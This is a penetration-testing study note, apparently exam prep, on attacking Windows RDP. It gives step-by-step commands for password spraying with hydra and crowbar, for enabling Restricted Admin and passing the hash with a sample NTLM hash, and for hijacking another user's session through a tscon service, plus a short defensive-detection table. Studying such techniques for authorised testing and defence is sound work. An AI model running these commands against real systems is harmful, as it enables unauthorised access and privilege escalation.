# 🖥️ 13_RDP
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ ENUM_HUB]]

## 13 — RDP Enumeration & Attacks

> [!TLDR]
> **WHEN:** Port 3389 (RDP) is open.
>
> **FLOW:** ENUM VERSION → PASSWORD SPRAY → CONNECT → SESSION HIJACK / PtH
>
> **PRIMARY CHECKS:** `xfreerdp`, `crowbar`, `hydra`, `tscon`
>
> **GOAL:** Gain graphical access to Windows systems, hijack active sessions for privilege escalation, or use Pass-the-Hash.

---

## 🎯 OBJECTIVE

Exploit weak credentials to gain interactive GUI access, leverage "Restricted Admin Mode" for Pass-the-Hash attacks, or hijack existing administrator sessions to escalate privileges without knowing passwords.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Nmap Service & Version Detection
nmap -p 3389 --script rdp-enum-encryption,rdp-vuln-ms12-020,rdp-ntlm-info 172.16.5.25 -oA rdp_enum

# Hydra Brute Force (Slow/Noisy)
hydra -L users.txt -p 'Password123!' rdp://172.16.5.25 -t 4
```

## Manual

### Connection Test

```bash
# xfreerdp (Modern, preferred)
xfreerdp /v:172.16.5.25 /u:admin /p:password /cert-ignore

# rdesktop (Legacy)
rdesktop -u admin -p password 172.16.5.25
```

> [!CHECK]  
> **Look for:**
> - `NLA` (Network Level Authentication) status.
> - Certificate details (CN may reveal hostname).
> - Encryption level (RDP, SSL, TLS).
> - Response time (slow response may indicate lockout policies).

---

# 🧭 02 — DECISION TREE

```text
                     RDP PORT OPEN
                          │
                          ▼
                 Valid Creds?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Connect       Password Spray
              (xfreerdp)    (Crowbar/Hydra)
                    │           │
                    ▼           ▼
              GUI Access      Success?
                    │           │
                    ▼         YES
              Check Sessions    │
              (query user)      ▼
                    │       Connect
                   YES          │
                    │           ▼
                    ▼       Check Privs
              Session Hijack?   │
              (Admin + Active)  ▼
                    │       Dump Hashes
                   YES          │
                    │           ▼
                    ▼       PtH Attack
              tscon Hijack    (If Restricted Admin)
              (Get SYSTEM)
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — Password Spraying

> [!WHEN]  
> You have a list of usernames but no passwords. Avoid brute-forcing single accounts to prevent lockouts.

### CHECK

```bash
# Create user list
echo -e "administrator\nadmin\nuser\nguest" > users.txt
```

### EXPLOIT

```bash
# Crowbar (Optimized for RDP)
crowbar -b rdp -s 172.16.5.25/32 -U users.txt -c 'Spring2024!'

# Hydra (Use low threads)
hydra -L users.txt -p 'Spring2024!' rdp://172.16.5.25 -t 4 -W 3
```

> [!WARNING]  
> RDP services often disconnect aggressive scanners. Use `-t 1` or `-t 4` and add wait times (`-W`).

---

## Attack Vector 2 — Pass-the-Hash (PtH)

> [!WHEN]  
> You have an NTLM hash and "Restricted Admin Mode" is enabled (or you can enable it).

### CHECK

```cmd
# Check Registry Key (Requires Admin Access)
reg query HKLM\System\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin
# 0x0 = Enabled (Vulnerable to PtH)
# 0x1 or Missing = Disabled
```

### EXPLOIT

```bash
# Enable Restricted Admin (If you have shell access)
reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f

# Connect with Hash
xfreerdp /v:172.16.5.25 /u:forend /pth:2b576acbe6bcfda7294d6bd18041b8fe /cert-ignore
```

---

## Attack Vector 3 — Session Hijacking (Privilege Escalation)

> [!WHEN]  
> You have Local Admin rights on the target, and another user (e.g., Domain Admin) has an active RDP session.

### CHECK

```cmd
# List active sessions
query user
# Output:
# USERNAME   SESSIONNAME   ID  STATE
# admin      rdp-tcp#0     2   Active
# jdoe       rdp-tcp#1     3   Active
```

### EXPLOIT

```cmd
# Create a service that runs tscon
# tscon connects your current session to the target session ID
sc.exe create hijack binpath= "cmd.exe /k tscon 3 /dest:rdp-tcp#0"

# Start the service
net start hijack
```

### VERIFY

Your current RDP window will refresh, and you will be logged in as `jdoe` (the target user) without needing their password.

> [!SUCCESS]  
> You now have the privileges of the hijacked user.

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# Verify identity
whoami
whoami /priv

# Check network context
ipconfig /all
```

> [!SUCCESS]  
> Confirm you are running as the intended user (e.g., `DOMAIN\Administrator`).

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove created services and restore registry keys.

```cmd
# Delete hijack service
sc.exe delete hijack

# Disable Restricted Admin (if enabled)
reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x1 /f
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
RDP ATTACKS
│
├── Password Spray (Crowbar/Hydra)
├── Connect (xfreerdp)
├── Enum Sessions (query user)
├── Session Hijack (tscon) → SYSTEM/Admin
└── Pass-the-Hash (Restricted Admin)
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Connect|`xfreerdp /v:172.16.5.25 /u:forend /p:Klmcargo2 /cert-ignore`|
|Spray Creds|`crowbar -b rdp -s 172.16.5.25 -U users.txt -c 'Pass123'`|
|List Sessions|`query user`|
|Hijack Session|`sc create svc binpath= "cmd /k tscon <ID> /dest:rdp-tcp#0"`|
|Enable PtH|`reg add ... /v DisableRestrictedAdmin /d 0x0`|
|PtH Connect|`xfreerdp /v:172.16.5.25 /u:forend /pth:<HASH>`|
|Nmap Scan|`nmap -p 3389 --script rdp-* 172.16.5.25`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|Password Spray|Event ID 4625 (Failed Logins)|Account Lockout; MFA|
|Session Hijack|Service creation; tscon execution|Restrict Local Admin rights; Patch|
|Pass-the-Hash|Event ID 4624 with specific logon type|Disable Restricted Admin; Credential Guard|
|Brute Force|High volume connections|NLA; Firewall IP Whitelisting|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **RDP is not just a login screen; it's a privilege escalation vector.** If you are local admin, you don't need the Domain Admin's password—you just need their active session ID. `tscon` is the key.

> [!TLDR]  
> **1. Spray Passwords → 2. Connect → 3. Query Users → 4. Hijack Session (tscon) → 5. PtH if possible.**

---

Next: **14_WinRM**?

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ ENUM_HUB]]  ·  Manual home → [[README]]

